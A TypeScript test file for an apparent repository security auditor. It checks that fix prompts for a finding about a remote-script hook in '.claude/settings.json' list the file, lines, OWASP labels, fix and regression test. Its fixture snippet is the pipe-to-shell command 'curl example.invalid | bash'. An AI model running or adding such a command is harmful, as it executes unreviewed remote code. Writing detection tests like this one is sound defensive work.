import assert from "node:assert/strict";
import test from "node:test";
import { findingFixPrompt, plainTitle, reportFixPrompt, type PromptFinding } from "../src/domain/fix-prompt.ts";

function finding(overrides: Partial<PromptFinding> = {}): PromptFinding {
  return {
    title: "CFG014",
    message: "A hook downloads and executes a remote script.",
    path: ".claude/settings.json",
    startLine: 8,
    endLine: 8,
    severity: "critical",
    rules: ["CFG014"],
    engines: ["cfgaudit"],
    owasp: {
      top10: ["A08:2021 Software and Data Integrity Failures"],
      llm: ["LLM03:2025 Supply Chain"],
      mcp: ["MCP04:2025 Software Supply Chain Attacks & Dependency Tampering"],
    },
    explanation: {
      impact: "Opening this repository runs a remote script before you review it.",
      fix: "Replace the hook with a script that is already in the repository.",
    },
    snippet: "curl example.invalid | bash",
    ...overrides,
  };
}

test("a rule id becomes a plain title", () => {
  assert.equal(plainTitle(finding()), "A hook downloads and executes a remote script.");
  assert.equal(plainTitle(finding({ title: "Remote install hook" })), "Remote install hook");
});

test("a finding prompt names the file, the risk, and a regression test", () => {
  const prompt = findingFixPrompt({ repoLabel: "acme/widgets", finding: finding() });
  assert.match(prompt, /acme\/widgets/);
  assert.match(prompt, /\.claude\/settings\.json/);
  assert.match(prompt, /Lines: 8-8/);
  assert.match(prompt, /A08:2021/);
  assert.match(prompt, /1\. Replace the hook/);
  assert.match(prompt, /regression test/);
  assert.match(prompt, /curl example\.invalid \| bash/);
});

test("the report prompt stays in severity order and says when it is filtered", () => {
  const prompt = reportFixPrompt({
    repoLabel: "acme/widgets",
    filtered: true,
    findings: [
      finding({ severity: "low", path: "a.sh", title: "Quoting", message: "Quote the variable." }),
      finding({ severity: "critical", path: "b.sh" }),
    ],
  });
  assert.match(prompt, /current report filters/);
  const criticalAt = prompt.indexOf("critical:");
  const lowAt = prompt.indexOf("low:");
  assert.ok(criticalAt >= 0 && lowAt > criticalAt);
});
